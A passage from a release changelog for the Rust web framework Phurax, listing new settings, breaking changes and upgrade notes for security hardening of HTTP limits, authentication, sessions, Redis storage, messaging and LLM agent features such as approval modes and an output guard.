  `header_read_timeout`, `idle_timeout`, `shares`; not `Copy`), `serve_with_limits` and
  `tls::serve_with_limits` take them; `serve` and `tls::serve` use the defaults.
  `ConnectionLimits::shares` (`phurax_web::ClientShares`) is the per-address count: listeners given
  clones of one `ConnectionLimits` share it, and `http3::Http3Config::with_connection_limits` makes
  HTTP/3 use the TCP listener's (`App::serve` does this).
- `http.rate_limit.trusted_proxies` takes addresses and CIDR ranges (e.g. `"10.0.5.0/28"`; `/0` is
  refused); `ConnectionLimits::trusted_proxies` is `Vec<phurax_core::IpNet>`, and
  `phurax_core::net::trusted_proxies(config)` / `is_trusted_proxy` load and match the list for
  every user of it (listener, rate limiter, `X-Forwarded-For`, WebSockets, OpenTelemetry, HTTP/3,
  Dev UI).
- HTTP/3: `[server.http3] handshake_timeout_secs` (10, 1 to 60); `idle_timeout_secs` (30, 1 to 600)
  also bounds a request body or response without progress.
- WebSockets: `[http.websockets] max_connections_per_client` (50) and `idle_timeout_secs` (300, `0`
  = never). `Principal::expires_at()` returns when the credential of a request ends (`exp` claim or
  signed URL expiry; `None` for API keys without an expiry, passkey sessions, client certificates
  and test identities). `Principal::revalidate_at()` (claim `revalidate_at`) returns when
  long-lived connections and streams opened with it close: `expires_at()`, or earlier for passkey
  sessions (5 minutes) and API keys (15 minutes).
- Server-sent events: `phurax_web::sse::end_at_expiry(response, principal)` and `end_at(response,
  time)` end an event stream at a given time; the application applies it to every route.
- Identity: `[auth.oidc.issuers.<name>] trust_roles = true` takes a further provider's roles and
  permissions as they are; `phurax_security::RESERVED_SUBJECT_PREFIXES`. `[auth.oidc]
  id_token_clients` (client ids that receive ID tokens; default the `[auth.session] client_id` when
  sessions are on, `[]` = off). `[auth.passkeys]
  register_max_auth_age_secs` (300, 30 to 86400) and `GET /auth/login?reauth=true` (asks the
  identity provider for `max_age=0`, `prompt=login`); `SessionInfo::authenticated_at`.
- Sessions: `[auth.session] max_pending_per_client` (1000), `max_sessions_per_subject` (100, memory
  store) and `logout_id_token_hint` (false). `SessionStore::put_new_session` (provided method,
  defaults to `put`), `MemorySessionStore::with_limits(per_client, per_subject)` and
  `phurax_security::session::client_bucket()`.
- mTLS: `[server.tls] client_crl_files = [..]` (PEM or DER revocation lists, read again when the
  files change, every `reload_secs` (60); needs `client_auth`). `phurax_core::ClientCertThumbprint`
  and `PeerCertificate::thumbprint()`.
- `app.store_secret` (`PHURAX_APP__STORE_SECRET`, at least 32 bytes, the same on every instance): an
  HMAC-SHA256 over namespace, key and value on sessions, pending logins, passkeys and WebSocket
  tickets in Redis.
- Idempotency: `[http.idempotency] max_entries_per_caller` (a hundredth of `max_entries`, at least
  100), `max_memory_bytes_per_caller` (a hundredth of `max_memory_bytes`, at least 64 KiB) and
  `max_request_bytes` (default `http.max_body_bytes`: how much of a body is read to fingerprint it);
  `idempotency_key::MIN_ENTRIES_PER_CALLER`, `MIN_BYTES_PER_CALLER`, `ENTRY_OVERHEAD` (256),
  `MemoryIdempotencyStore::caller_share()`, `IdempotencyStore::retry_after` (default `None`);
  metric `http_server_idempotency_store_full_total{reason}` (`caller_share`, `network_share`,
  `store_full`) and outcome `caller_full` in `http_server_idempotency_total`.
- Rate limits: `http.rate_limit.max_entries` (100000, at least 1): the most counters of the memory
  store (also the fallback while Redis is down). `RateStore::hit_owned` with `rate_limit::RateKey`
  and `RateStore::hit_limited` (both defaulted, Redis unchanged),
  `MemoryRateStore::new(max_entries)`, `rate_limit::DEFAULT_MAX_ENTRIES`, `MAX_OVERFLOW`,
  `RateLimits::fallback_max_entries`; metric `http_server_rate_limit_aggregated_total`.
- Credential re-checks: `phurax_core::CredentialCheck` and the container registry
  `CredentialChecks` (`CredentialChecks::of(container)`, `add`, `still_valid`);
  `ApiKeys::principal_still_valid` and `Sessions::principal_still_valid`, registered by the API-key
  and session extensions. Session principals carry the claims `phurax_session` (a hash of the
  session id, not the cookie) and, for passkey sessions, `phurax_passkey`.
- GraphQL: `[graphql] max_root_fields` (20) and `max_root_mutations` (10).
- Webhooks: `Webhooks::handle(name, &hook, |hook| async { … })` verifies a delivery, claims its
  `webhook-id` in the replay store and runs the handler; `[webhooks] replay_store = "auto" | "redis"
  | "memory"` (auto: Redis when the redis extension is configured).
- Health: `[grpc] max_health_watchers` (100, at least 1) and `max_health_watchers_per_client` (a
  tenth of `max_health_watchers`), metric `grpc_health_watch_refused_total`;
  `Container::readiness()` with `CheckOutcome`, `READINESS_CACHE` (1 s) and `CHECK_TIMEOUT` in
  phurax-core.
- OpenTelemetry: `[otel] allow_plaintext` (prod: allow an `http://` collector off this host);
  `otel::continue_trace_from(span, headers, trusted)` and `otel::link_trace(span, headers)` for
  transports with a trust rule; `messaging.trust_incoming_context` (false; `true`/`"always"`
  continue the producer's trace, `"never"` = `false`, other words are refused at startup).
- Messaging: `messaging.dead_letter_retries` (12): how often Kafka publishes a dead letter again
  before the consumer stops, and after how many deliveries JetStream reports the consumer.
- Validation: `phurax_core::validate::MAX_FIELD_ERRORS` (100), the most field errors a `422` lists.
- AI: `[llm] image_hosts`, `[llm.approvals] requester_ttl_secs` (3600, 60 to `ttl_secs`), `[a2a]
  max_runs_per_minute` and `[ag_ui] max_runs_per_minute` (30, `0` = off), `[mcp]
  serve_approval_tools` (false), `phurax::ai::guard::scan_json`.
- `cargo-phurax sbom --package <name> [--target <triple>]` writes the SBOM of one binary (its normal
  and build dependencies only); release SBOMs use it. New projects get a `.dockerignore` (`/target`,
  `.git`, `.env`, `.env.*`, `/pki/`, `**/*.key`).
- Metric `audit_trail_dropped_total`; `phurax::audit_trail::QUEUE` (65,536), `REFUSALS` (half of
  it, the most refusals and failures waiting) and `DROPPED_SOURCES` (1000, the client-and-action
  pairs the `audit_trail.dropped` record counts by name); its `refusals` field holds `by_action`,
  `other_actions`, `by_source`, `by_network` and `other`.
- Dev Services: `DevService::secret_env(KEY)` gives a container a random password, read back on
  reuse; `Running::secret()` / `require_secret()`.
- Data map: `#[derive(Classified)]` also registers the field types of a type's unclassified
  fields (`phurax::data::ClassifiedNesting`, `field_types_of`), and `phurax::data::report()` follows
  them and the routes' JSON schemas to nested classified types.

### Changed

- `cargo-phurax new` with a CLI installed from crates.io takes Phurax from crates.io in the same
  version, no longer from the git tag. A CLI built from a git checkout still pins its commit.
- Every package contains the license texts and a README; docs.rs builds with all features.
- The minimum supported Rust version is 1.95 (was 1.94): Tokio's dependency parking_lot 0.13 needs
  it.
- **Breaking:** Phurax has its own HTTP layer on hyper, the crate `phurax-http`, in place of axum and
  tower. The same application answers about 40 % more requests per second and spends 2.8 instead of
  7.0 µs per request in the framework. Controllers do not change. Own routers and middleware
  (`Extension::routes`, `Extension::wrap`, `App::router`) use `phurax::http` where they used `axum`:
  the names are the same (`Router`, `routing::get`, `extract::Path`, `middleware::from_fn`, …).
  - Tower layers and services no longer fit into a router; write them with `middleware::from_fn`.
  - In tests, `app.router().oneshot(request)` needs no `tower::ServiceExt`.
  - `from_fn` takes functions of the request and `Next` only, without extractors before them.
  - The answer to an invalid path parameter names the parameter, no longer the submitted value.
  - Server-sent events: a line break in an event's name or id becomes a space instead of a panic.
  - CORS: only real preflight requests (`OPTIONS` with `Origin` and
    `Access-Control-Request-Method`) are answered by CORS itself; other `OPTIONS` requests reach the
    routes. An origin that is not allowed gets no CORS header at all.
  - The log event `response failed` for `5xx` comes from `phurax_observability` instead of
    `tower_http::trace::on_failure`, with the fields `status` and `latency_ms`.
- Requests cost less in the framework: 2.7 instead of 4.4 µs with `log.level = "info"`, 2.1 instead
  of 2.8 µs with `"error"`. The JSON of a request's span is no longer parsed and rewritten when its
  status is recorded; metric handles, random bytes for request ids and complete response bodies are
  reused. Log lines (up to the order of a span's fields), metrics, headers and ETags are the same.
- `http.request_timeout_secs` counts from the first time a handler waits, so a handler that never
  waits needs no timer (it could not be interrupted before either).
- `cargo-phurax new` and `cargo-phurax skill` install the skill for Codex as well
  (`.agents/skills`, next to `.claude/skills`; `--global`: both in the home directory). `--dir`
  still writes only to the directory it names.
- **Breaking:** `phurax_client::AddressPolicy` has a new public field `proxy`; struct literals
  without `..Default::default()` must add `proxy: None`.
- Streams, sockets and streamed agent runs opened with an identity-provider (OIDC) browser session
  now end within 5 minutes, as those of passkey sessions did; clients reconnect.
- `pki issue` warns about every CA key `pki ca` did not create for this user (also outside a Cargo
  project and in a git work tree that ignores it); the warning about keys outside git is gone.
- With `[auth.session] store = "redis"`, DPoP requests now depend on Redis (see `replay_store`).
- Log and audit fields with text from clients, peers or models write control characters as
  `\u{..}`; tool names and error types used to show `?` for them.
- SQLite outbox and idempotent messages: rows are leased for 60 s (renewed while the batch runs)
  instead of being held under the write lock. `phurax_outbox` gains the columns `lease` and
  `lease_until` (added on startup), a new table `phurax_processed_leases`.
- LLM: an own `[llm.pii] patterns` entry that can match whitespace needs a maximum length of at most
  4096 bytes, or startup fails.
- WebTransport audit events (`webtransport.session`, `.refused`, `.expired`) carry `client_ip`.
- `cargo-phurax audit`: cargo-deny and cargo-audit output is captured and escaped, no longer
  coloured.
- Release: container images are built without registry access and published by a separate
  `publish-images` job (skopeo copy by digest, then cosign signature and provenance).
- Knowledge: the documentation of the PDF slots now says what they do: a freed slot goes to the
  tenant that has waited longest; with more slow tenants than slots, some wait.
- **Breaking:** LLM (Anthropic): a conversation run on behalf of a caller without a tenant
  (`Chat::on_behalf_of`, also an agent run for a principal) is no longer cached up to its last turn
  unless `llm.models.<name>.cache` is set explicitly, as already for tenants: the provider's cache
  is shared by all requests under one API key, so a cache hit could confirm another user's exact
  guess of a recent conversation. The system prompt and tools are still cached, and so are
  conversations without a caller or tenant (jobs).
- **Breaking:** `[mcp_clients]` and `[a2a_clients]` without `roles`, `as_user` or `any_caller =
  true` now refuse to start in prod whenever callers can have a tenant, not only with
  `auth.oidc.tenant_claim`. The tenant sources are a `tenant_claim` of any
  `[auth.oidc.issuers.<name>]`, a `tenant` of an API key or mTLS client in the configuration, and
  `[auth.api_keys] enabled = true` (keys issued at runtime may carry a tenant). The error names the
  settings found. Dev and test only warn, as before.
- **Breaking:** Redis: in prod the Redis idempotency store (`http.idempotency.store = "redis"`)
  needs `app.store_secret` (start error, naming the setting; `app.allow_store_without_secret =
  true` opts out with a warning). Redis caches (`#[cached(store = "redis")]`) without it do not
  stop the start but stay off: every call computes its value, and an error naming
  `app.store_secret` is logged at most every 30 seconds per cache. A secret that is set but shorter
  than 32 bytes stops the start. Values and records written before this release are not read
  (a cache miss, a free Idempotency-Key).
- **Breaking:** OIDC: a string claim is split on spaces only when it is a scope claim (`scope` or
  `scp`, also nested such as `ext.scope`). A string `roles_claim` is one role, a string
  `permissions_claim` other than `scope`/`scp` is one permission, and `role_mapping` keys match the
  whole value. Arrays are read as before. Identity providers that send several roles as one
  space-separated string must send an array.
- **Breaking:** `phurax::ai::ToolRegistration` has a new field `outbound` (set by the new
  `#[tool(outbound)]` option). Code that builds a `ToolRegistration` by hand needs `outbound:
  false` for the previous behaviour.
- HTTP/3: response data a client has not acknowledged is bounded to 2 MiB per connection (quinn's
  default was 10 MB), so one connection moves at most 2 MiB per round trip (about 160 Mbit/s at
  100 ms). QUIC `DATAGRAM` frames are refused without WebTransport (the peer gets a protocol
  violation); with WebTransport, datagrams are buffered up to 64 KiB per connection in each
  direction (was 1.25 MB in, 1 MiB out), the oldest dropped first.
- **Breaking:** `cargo-phurax pki`: the `.dockerignore` check reads patterns in a stricter Docker
  dialect. Lines that Docker's Go-regexp reading matches differently from a glob (a class that can
  match `/` such as `[^c]`, `\` before a letter or digit, a trailing `\`, `^` outside a class, `*`
  or `?` inside a class) are no longer compiled: they never count as excluding a key and always as
  including it again. A `.dockerignore` that relied on such a line to exclude the keys is now
  refused; write the line without these forms (e.g. `pki/ca.key`).
- **Breaking:** OIDC: outside dev/test the `oidc` extension no longer starts while a provider's
  ID-token check is off only because `id_token_clients` is unset (no `[auth.session]` login client
  as default, and always for `[auth.oidc.issuers.<name>]`): an ID token of an app registered with
  the API's audience as its client id was accepted as a bearer access token. Set `id_token_clients`
  to the client ids of such apps, or to `[]` to accept the risk; an explicit setting keeps the
  previous behaviour. dev/test only warn.
- **Breaking:** Passkeys: the audit event of a passkey session that ends is now
  `session.passkey_ended` (was `session.passkey_removed`): the passkey was removed, or the
  identity-provider login behind it is older than `auth.passkeys.snapshot_max_age_secs` (then also
  `session.passkey_snapshot_expired`). Alerts and filters on the old name need the new one.
- **Breaking:** `[server.tls]` or `[auth.mtls]` without the `tls` feature, and `[server.http3]
  enabled = true` without the `http3` feature, are a start error in every profile, naming the
  feature to add (`cargo-phurax add tls` / `add http3`). Before, the app silently served plain HTTP
  without client certificates. `[server.tls]` with only `http3` enabled (QUIC with TLS, TCP plain)
  is refused the same way.
- **Breaking:** LLM: outside dev and test, an agent with `approve` tools no longer starts while
  `[llm.approvals] mode` is unset; before, prod only logged a warning and the reviewer model
  decided. Set `mode = "human"` to have a person decide, or `mode = "auto"` to knowingly let a
  reviewer model decide. Dev and test keep `"auto"`.
- **Breaking:** LLM: `Agent::approval_reply` handed the answer to any caller with the requester's
  subject and tenant, also one from another identity source. It now also needs the same identity
  source (the verified token issuer, else the framework's API-key, signed-link or client-certificate
  marker). Answers saved before this change are no longer handed out: they are `404`, and the
  requester asks again.
- **Breaking:** LLM (Anthropic): a tenant's conversation is no longer cached up to its last turn
  unless `llm.models.<name>.cache` is set explicitly. The provider's cache is shared by all requests
  under one API key, so a cache hit could confirm another tenant's exact guess of a recent
  conversation. The system prompt and tools are still cached, and so are conversations without a
  tenant.
- **Breaking:** Fault tolerance: an upstream `4xx` answer through the REST client (a `400`, `404`,
  `422` …) was a `500` that `#[retry]` repeated and `#[circuit_breaker]` counted, so any caller
  could open the breaker shared by all callers with input the upstream rejects. Such answers are now
  marked with the new error type `phurax::rest::UpstreamRejected` (the `500`'s source was an
  `io::Error`) and are neither retried nor counted. An upstream `408 Request Timeout` is now `503`
  (was `500`), like `429`, `5xx` and timeouts, and stays retryable.
- **Breaking:** REST client token exchange: the token endpoint refusing the caller's own token
  (`.on_behalf_of`, e.g. `400 invalid_grant`) was a `503` that `#[retry]` repeated and
  `#[circuit_breaker]` counted, so one caller with a bad token could open a breaker shared by all.
  It is now a `500` marked `phurax::rest::UpstreamRejected`, neither retried nor counted. Refusals
  of the application's own credentials (`401`, `invalid_client`, `unauthorized_client`,
  `unsupported_grant_type`) and of the client-credentials grant stay `503`.
- **Breaking:** Knowledge: `knowledge.max_pdf_decompressed_bytes` is lowered like
  `knowledge.max_pdf_work_bytes` to fit the process's memory limit (32 MiB under 256Mi, 64 MiB under
  512Mi), with a warning; the configured value stays the upper bound. Checking a PDF decodes every
  stream once, which was outside the fitted budget. Under such limits, PDFs whose streams decompress
  to more than the fitted value are refused.
- `#[rate_limit]` generated code passes the endpoint's access rule to
  `phurax::rate_limit::__endpoint` (hidden API), and `phurax_web::RouteLimiter::refuse` takes the
  verified signed-URL grant and client address (hidden API).
- **Breaking:** `Agent::approve` and `Agent::reject` no longer hand the requester's answer to the
  approver: the returned `AgentReply` has an empty `text` (steps, usage, stop and the next waiting
  call stay). The requester fetches the answer once with the new `Agent::approval_reply(&requester,
  id)` (same subject and tenant, within `[llm.approvals] ttl_secs`; `404` for anyone else and on a
  second fetch). Applications that showed `approve(..).text` must fetch it for the requester.
- `McpClient::tools` returns `Result<Arc<Vec<RemoteTool>>>` and `A2aClient::card`
  `Result<Arc<RemoteAgent>>` (were references); with `as_user = true` both are read and kept per
  caller.
- `[messaging.kafka]`: unless `message.max.bytes` is set, the producer now takes records up to
  `messaging.max_payload_bytes` + 64 KiB (about 1.11 MB by default) instead of librdkafka's
  1,000,000 bytes, which was below the 1 MiB payload limit. Topics need a broker-side
  `max.message.bytes` at least that large. Kafka and NATS size errors on publish are `413`
  (before: `500`).
- REST client: a name refused for resolving to an internal address fails with `503` like an
  unreachable host (before: `400`); `localhost` and `*.localhost` are refused with `400` before
  any lookup. URL-check refusals are counted in `http_client_request_duration_seconds` with
  `error_type="refused"`.
- With Redis caches configured, `phurax::cache::invalidate(name)` returns `true` also for a name
  this instance never used (and leaves a generation key for it); `invalidate_all` also clears
  caches under the prefix that this instance never used.
- `POST /auth/logout` writes an audit event only for a session that existed, with its subject and
  `outcome = "success"`.
- `cargo-phurax audit` notes the project's `deny.exceptions.toml`, which cargo-deny always reads.
- `cargo-phurax audit-trail verify` says "complete" only with `--complete`; otherwise
  `verified: unaltered up to the last signed record`.
- The help of `dev`, `verify`, `routes`, `proto`, `cbom`, `aibom`, `third-parties`,
  `threat-model`, `api-diff` and `data-map` warns that they build and run the project's code.
- Batch LLM requests reserve each chat's input and `max_tokens` against the budget when sent;
  chats that no longer fit are refused before the batch goes out.
- `part.save(dir)` on a text field returns `400`; `Uploads` without the hardening layer answers
  `500`.
- `phurax_core::audit::set_sink` is now `add_sink`: several sinks (the audit trail and the
  security event stream) receive every `phurax::audit` event.
- Knowledge searches are hybrid by default (meaning and words); set `[knowledge] search =
  "vector"` for the earlier behaviour. `knowledge::Query` has a new field `words`. With a rerank
  model, `Hit::score` is the rerank score instead of the cosine similarity.
- `phurax::llm::Usage` is `#[non_exhaustive]`: build one with `Usage::new(input, output)`.
  Tenant budgets now count `counted_tokens` (weighted by price) instead of input plus output.
- `phurax-sqlx` is generic over the SQL dialect: `phurax::db` is `phurax_sqlx::postgres` (or
  `mysql`, `sqlite`); `Entity`, `Unscoped` and `TenantScoped` take the backend as a type
  parameter. Code using `phurax::db::*` and `#[derive(Entity)]` is unchanged; code naming
  `phurax_sqlx::Db` or `phurax_sqlx::PostgresExtension` directly uses `phurax::db::Db` and
  `phurax::db::DbExtension` now.
- `phurax::cluster_lock::PgClusterLock` is `DbClusterLock` and takes the database's `LockStore`.
- Outbox, idempotent consumers, cluster locks and runtime API keys use the backend contract in
  `phurax::core::db` instead of PostgreSQL SQL. PostgreSQL keeps its tables unchanged.
- chrono is no longer a dependency of Phurax (RUSTSEC-2026-0543, unmaintained): the `chrono`
  features of sqlx and the drivers are off, and `cargo deny` bans it except inside the Cassandra
  driver, which still needs it. Use `phurax::db::Timestamp` (jiff) for time columns.
- Outbox message ids without an id of the application are generated by the application (UUID v4)
  instead of the database.
- Redis keys of WebSocket tickets, sessions, passkeys, idempotency records and rate-limit counters,
  and the default `#[cached(store = "redis")]` prefix, are now `phurax:<app.namespace>:…` (new
  `[app] namespace`, default `app.name`, else the executable's name). After the upgrade, records
  already stored in Redis are not found: users sign in again, and passkeys registered with
  `auth.session.store = "redis"` must be registered again. Set `cache.redis.prefix =
  "phurax:cache"` to keep reading old cache entries.
- Users of a further identity provider (`[auth.oidc.issuers.<name>]`) get the subject
  `oidc:<name>:<sub>` and the tenant `oidc:<name>:<tenant>`; `shared_subjects = true` per issuer
  keeps the raw values. Issuer names are limited to letters, digits, `-` and `_`.
- Passkey users must log in at the identity provider once after the upgrade (see Security).
- `#[cached]` methods without `name = "…"` are named `module::Type::method` (was
  `module::method`); `invalidate` calls for such methods use the new name.
- The `graphql.refused` audit event is emitted once per request with the fields `fields` and
  `count` (was one event per field with `field` and `code`).
- Feature `http3` enables `tls`: with HTTP/3 on, `[server.tls]` is read and validated.
- `BudgetStore` has a new method `release` (default: the reservation stays counted).
- `cargo-phurax third-parties --check` fails on unencrypted `amqp`, `mqtt`, `ldap` and `ftp`
  connections to other hosts.
- Oracle repositories refuse tenant ids longer than 1000 bytes with `400` (Oracle could not
  compare longer ones exactly).
- A WebSocket ticket sent to an endpoint without a `WsUpgrade` is used up and the request runs
  as anonymous; ticket handshakes count against `#[rate_limit]` of the WebSocket endpoint, not the
  global per-principal limit. Hand-written `WsUpgrade` routes outside `#[controller]` do not get
  the ticket's principal.
- Incoming `traceparent` is continued only from peers in `http.rate_limit.trusted_proxies`
  (`[otel] trust_incoming_context = "always"` restores the old behaviour); services called
  directly by other services start their own trace unless configured.
- The Dev UI answers only loopback clients with a localhost `Host` (`[devui] allow_remote = true`
  in the dev profile opens it).
- `cargo-phurax audit-trail verify` and `phurax::audit_trail::verify` fail without a trusted
  public key (`--unpinned` / `Expect { allow_unpinned: true, .. }` for a consistency check);
  `Report` has new fields `heads` and `pinned`.
- `cargo-phurax pki ca` / `pki issue` refuse to write keys into a git work tree that does not
  ignore them (`--allow-unignored`).
- Token-claim permissions ending in `*` are ignored (`auth.oidc.permissions_claim_wildcards =
  true` restores them).
- With `auth.session.store = "redis"`, at most `max_sessions` pending logins are kept (needs
  Redis 5 or later; not for Redis Cluster).
- After `Erasure::erase`, `seal` for the subject fails with `409` until `forget_erasure`; subject
  ids starting with `phurax:erased:` are refused with `400`.
- Remote MCP tools and A2A agents get personal-data placeholders unless `restore_pii = true`;
  `[llm.pii] restore = false` also keeps placeholders for local tools.
- Upgrade notes for the security fixes below:
  - In prod, an application that uses Redis (sessions, WebSocket tickets, rate limits, idempotency,
    caches, webhooks, LLM approvals and budgets) must set `app.name` or `app.namespace`; the
    executable's name is no longer used as the namespace and the start fails otherwise.
  - Further OIDC providers (`[auth.oidc.issuers.<name>]`) grant no roles or permissions unless
    mapped with `role_mapping`; set `trust_roles = true` to keep taking them as they are.
    `permissions_claim` on such a provider without `trust_roles` stops the start. A startup warning
    names providers without a mapping.
  - An untyped bearer token whose `aud` names a client that receives ID tokens
    (`auth.oidc.id_token_clients`, by default the `[auth.session] client_id`) must carry an
    access-token claim (`scope`, `scp`, `client_id`, `cid`, `azpacr`, `appidacr`, `token_use`),
    otherwise `401`. If the identity provider issues such minimal access tokens for that client, set
    `id_token_clients = []`, or better give the API its own audience. Tokens with a `token_use`
    other than `access` (Amazon Cognito ID tokens) are refused.
  - `[auth.session] post_logout_redirect_uri` must be an absolute `https://` URL outside dev/test.
    `logout_url` no longer carries `id_token_hint` (`logout_id_token_hint = true` restores it;
    without it the identity provider may ask the user to confirm the logout).
  - Adding a passkey needs an identity-provider login at most `register_max_auth_age_secs` (300)
    old, otherwise `403`. Passkey sessions stored before the upgrade carry no credential id and end
    once.
  - API keys issued at runtime run as `api-key:<name>#<id>` instead of `api-key:<name>`; pass
    `NewApiKey::subject` to keep one identity across rotated keys. Configured key names may contain
    only letters, digits, `-`, `_` and `.`.
  - Paused agent runs and token budgets in Redis are under `phurax:<app.namespace>:llm:…`: runs
    stored before the upgrade are not found, and budget counters restart once. A run of a caller
    without a token expiry (API keys without one, passkey sessions, client certificates), or whose
    credential the server can revoke (API keys, browser and passkey sessions, even with a later
    expiry), can only be decided for `requester_ttl_secs` (3600); a run continued after an approval
    keeps the bound of its first pause. When the decision comes, a revoked or expired key or an
    ended session (logged out, timed out, passkey removed) discards the run with `409`; a check that
    fails (store down) answers `503` and the call keeps waiting. An `Llm` that has no check for an
    API key or session caller (built outside the application, or without the API-key or session
    extension) answers `409` and keeps the call waiting. With `auth.session.store = "memory"` and
    several instances, a session made on another instance counts as ended: use a shared session
    store for approvals.
  - In prod with `auth.oidc.issuer`, the MCP server needs `[mcp] resource` (the start fails
    otherwise). Tools that an agent calls only after approval are no longer served on `/mcp`
    (`serve_approval_tools = true`).
  - LLM answers withhold images from other hosts as `[WITHHELD_IMAGE]`; list the hosts you serve
    images from in `[llm] image_hosts`. The guard also withholds `<script>`, `<style>`, `<iframe>`,
    `<object>`, `<link>`, `<meta>`, event handlers, `srcset`, `poster`, `background`, CSS `url()`
    and `href` on non-link elements; `image_hosts = ["*"]` turns off this whole HTML check, not only
    the image hosts. In streams, an unfinished image, tag or link is held back up to 4 KiB, then
    sent defused (`\![`, `&lt;img`). A2A and AG-UI allow 30 runs per caller and minute (A2A counts
    only `message/send`); AG-UI passes assistant messages of the client to the model as unverified
    earlier replies inside the next user message.
  - HTTP connections close after 300 s without a byte or without an open request
    (`http.idle_timeout_secs`; HTTP/2 pings no longer keep them open) and WebSockets after 300 s
    without traffic (`http.websockets.idle_timeout_secs`): send pings on quiet sockets. WebSockets,
    WebTransport sessions and server-sent event streams (on every route: controllers, MCP progress
    streams, AG-UI, `into_sse()`, own routers) end at `Principal::revalidate_at()`: when the
    credential they were opened with expires, and for passkey sessions within 5 minutes and API keys
    within 15 minutes, so clients must reconnect (a logout, removed passkey or revoked key then
    takes effect; `EventSource` reconnects itself). Closing the connection under a socket held by
    other tasks, and the WebSocket idle timeout, need phurax's listener and HTTP/1.1: under plain
    `axum::serve` or over HTTP/2 only the handler is stopped, and a warning is logged once.
  - HTTP/3: a connection with no open request closes after `server.http3.idle_timeout_secs` (30)
    even when the client sends QUIC PINGs; a WebTransport session that moves no data for that long
    (no stream, byte, datagram or other request) closes too, so send a datagram as a heartbeat; and
    a request whose body sends nothing, or whose response the client takes nothing of, for that long
    is ended. A client that pauses an upload or download longer loses that request: raise
    `idle_timeout_secs` (at most 600) for slow clients. A QUIC handshake not done within
    `handshake_timeout_secs` (10) is dropped.
  - One client address holds at most `http.max_connections_per_client` (256) connections over TCP
    and HTTP/3 together; further ones are closed at once. Behind a proxy that is not in
    `http.rate_limit.trusted_proxies`, all clients share the proxy's share: list the proxy there
    (and limit connections on the proxy) or raise the limit. The log names a client address the
    first time it reaches the limit. `trusted_proxies` takes CIDR ranges; list only the proxies
    themselves (in Kubernetes the ingress controller's pod IPs or a range only its pods get), never
    a whole pod network, whose every pod could then forge its client address.
  - A `422` lists at most 100 field errors; when there were more, its `detail` reads "the request
    is invalid (the first 100 errors)".
  - Text, CSV, Markdown and JSON uploads that contain HTML tags (also inside JSON strings) are
    refused with `415` unless an active type is allowed by name.
  - The idempotency memory store never evicts a kept key before its ttl. A caller over its share
    (`max_entries_per_caller`, `max_memory_bytes_per_caller`: a hundredth of the store by default,
    at least 100 keys and 64 KiB), or the anonymous callers of one network (IPv6 `/48`, IPv4 `/24`)
    over a tenth together, get `429` for new keys, and a full store `503`, both with `Retry-After`;
    replays and requests without a key are unaffected. `max_entries` defaults to 100000, and each
    key counts its response plus 256 bytes against `max_memory_bytes`. An integration that sends
    more than 1000 idempotent requests per `ttl_secs` gets `429` unless its share is raised.
    Responses larger than what is left of the caller's byte share (655 KiB with the defaults, below
    `max_response_bytes`) are sent but not kept, so a retry gets `409`. In prod the memory store
    logs a warning at startup: use `store = "redis"` for endpoints with side effects. Idempotent
    endpoints read at most `http.idempotency.max_request_bytes` (default `http.max_body_bytes`) of a
    body, also for multipart requests; raise it for idempotent uploads.
  - GraphQL requests with more than 20 root query fields or 10 root mutation fields (aliases and
    fragments included) get `400`.
  - In prod, an `http://` OpenTelemetry collector off this host (`otel.endpoint` or
    `OTEL_EXPORTER_OTLP_*ENDPOINT`) stops the start unless `otel.allow_plaintext = true`. Message
    consumers start their own trace and link to the producer's (`messaging.trust_incoming_context =
    true` continues it).
  - `#[incoming]` payloads are checked against their `#[derive(Validate)]` rules; a message that
    breaks them goes to `<topic>.dlq`. A failed message whose dead-letter publish fails is no longer
    acknowledged: Kafka publishes the dead letter again (not the handler) with a backoff (1 s
    doubling to 30 s) at most `messaging.dead_letter_retries` (12, about four minutes) times, then
    stops the consumer without committing; the messaging health check reports it until the
    dead-letter topic is writable and the application is restarted. JetStream naks it with a delay
    and reports the consumer in the health check after that many deliveries.
  - Idempotent consumers record CloudEvents ids per `source` (`ce_source`/`ce-source`, or `source`
    of structured events): CloudEvents messages handled before the upgrade may be handled once more.
    Pass the `MessageId` the handler received to `Processed::contains`.
  - Erasure refuses subject ids with leading or trailing whitespace (`400`).
  - Audit trail records are written in format v2 (signed over their whole content); `cargo-phurax
    audit-trail verify` checks v1 and v2. The verifier reads `audit_trail` only at the top level,
    under `fields`, `jsonPayload` or `jsonPayload.fields`.
  - A full security event queue drops events fairly per source (client address, IPv6 `/64`; else
    the user; else the action) instead of the oldest event overall. Failures below High severity and
    all other events (successes, account changes, audited actions) each hold at most half of
    `[security_events] queue`, also while the other half is empty.
  - gRPC `Health/Watch`: one client (address, IPv6 `/64`) holds at most
    `grpc.max_health_watchers_per_client` (a tenth of `max_health_watchers`) streams. When all are
    taken, only a stream (open for at least a minute) of a network over its share (IPv6 `/48`, IPv4
    `/24`) ends for a new client, with `UNAVAILABLE`; otherwise the new stream gets
    `RESOURCE_EXHAUSTED`. `max_health_watchers = 0` is a configuration error (`health = false` turns
    Health off).
  - `Container::readiness()`: a check that panics no longer re-panics in the caller; readiness
    reports a failed `readiness` outcome and the next probe runs the checks again.
  - `#[cached(store = "redis")]` keys are `<prefix>:<length of the name>:<name>:<hash>`: values
    cached before the upgrade are not read again and expire by their TTL.
  - With `[otel] trust_incoming_context = "trusted_proxies"`, a trusted proxy's `traceparent` is
    continued only if the request names its hops (`X-Forwarded-For` or `Forwarded: for=`) and all
    of them are trusted proxies: make the proxy send one of these headers, or traces start anew at
    the application.
  - MongoDB: scoped `find(..).all()`, `optional()` and `one()` filter and sort under the `simple`
    (binary) collation, whatever the collection's default collation, so case- or accent-insensitive
    matches and orders no longer apply there.
  - SQL Server: a pooled connection is closed instead of reused after a procedure call or dynamic
    SQL (`EXEC …`, `sp_executesql`, a bare procedure name), a temporary table, a `SET` option
    anywhere in the text or a transaction or cursor the text opens, on every path (`Db::query`,
    `Db::execute`, repositories, `Connection::query`/`execute`), and after migrations; such calls
    cost a new connection.
  - mTLS: a revocation list in `server.tls.client_crl_files` past its `nextUpdate` refuses the
    client certificates of its issuer (others with a current list pass): publish the next list in
    time (it is read again within `reload_secs` when its content changed).
  - Knowledge: `max_pdf_work_bytes` also counts the work of loading a PDF, not only of reading its
    text, and the PDFs of one tenant are parsed one at a time. Rare legit files are refused:
    encrypted files with object streams, object streams inside object streams, `/Length` chains over
    4 hops, more than 1024 cross-reference sections, more than 4096 cross-reference entries that
    point at no object. The limit also counts what parsing builds in memory (about 150 bytes per
